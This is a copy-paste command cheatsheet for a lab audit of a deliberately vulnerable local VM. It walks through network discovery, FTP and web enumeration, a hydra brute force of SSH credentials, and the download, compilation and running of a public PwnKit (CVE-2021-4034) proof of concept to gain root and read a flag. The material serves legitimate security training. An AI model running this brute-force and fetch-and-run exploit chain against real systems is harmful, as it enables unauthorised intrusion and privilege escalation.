# Audit Cheatsheet — Commands Only

Quick copy-paste reference for the live audit. No explanations — see `AUDITME.md` for the
full walkthrough with notes on why each fix is needed.

```console
# 1. Repo content check
ls -la README.md flag.png LICENSE

# 2. Explain Privilege Escalation — verbal, no command

# 3. Verify VM image SHA1 (run from the repo root)
sha1sum 01-Local1.utm.zip
# expect: d4a40ca50044778ddc01a57ac16382e4140000e0

# 4. Find the active network interface — NOT hardcoded, it changes per
# location/adapter (e.g. en0 on Wi-Fi, en8 on a wired USB adapter).
IFACE=$(route -n get default | awk '/interface:/{print $2}')
echo "$IFACE"
ifconfig "$IFACE"

# 4a. Boot VM (UTM GUI, Bridged mode — matches whatever $IFACE is above) or:
utmctl list
utmctl start "01-Local1"

# 4b. Get the VM's fixed MAC address from its .utm bundle
grep -A1 MacAddress 01-Local1.utm/config.plist

# 4c. Find the VM by that MAC address (more reliable than diffing before/after
# scans — on a busy network, unrelated devices can blip in/out and get
# mistaken for the VM)
sudo nmap -sn -e "$IFACE" <YOUR_SUBNET>/24
# -> find the "Nmap scan report for <ip>" block whose "MAC Address:" line
#    matches the VM's MAC from 4b — that <ip> is TARGET_IP

# 5. Become root
sudo nmap -sV -p- -e "$IFACE" <TARGET_IP>

nmap --script ftp-anon -p 21 <TARGET_IP>
curl ftp://<TARGET_IP>/
curl -v -Q "SITE HELP" ftp://<TARGET_IP>/

gobuster dir -u http://<TARGET_IP>/ -w /tmp/common.txt -x txt,php,html,bak,zip,tar,gz,sh,c,conf

# This VM's sshd only offers the legacy ssh-rsa host key type, which modern
# OpenSSH clients disable by default — re-enable it explicitly.
SSH_COMPAT=(-o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa)
ssh "${SSH_COMPAT[@]}" -o PreferredAuthentications=none <TARGET_IP>

printf 'ftp\nroot\nadmin\n' > /tmp/users.txt
printf 'ftp\nftp123\nadmin\npassword\n' > /tmp/passwords.txt
# -o (output file) must come BEFORE the target, or hydra errors with
# "Invalid target definition!"
hydra -L /tmp/users.txt -P /tmp/passwords.txt -o /tmp/hydra_out.txt -t 4 ssh://<TARGET_IP>
# -> ftp:ftp

ssh "${SSH_COMPAT[@]}" ftp@<TARGET_IP>
# password: ftp

id
uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
pkexec --version
dpkg -l | grep -i policykit

cd /tmp
curl -o poc.c https://raw.githubusercontent.com/arthepsy/CVE-2021-4034/main/cve-2021-4034-poc.c
gcc poc.c -o poc
./poc
id   # expect: uid=0(root)

# 6. Show the flag
cat /root/root.txt

# 7. Explain each exploit and its fix — verbal, see README.md
```

> These are the same fixes already automated in `audit.sh` (see AUDITME.md → "Why
> `audit.sh` exists"). Kept here as a manual fallback in case the script itself
> isn't usable on the day.
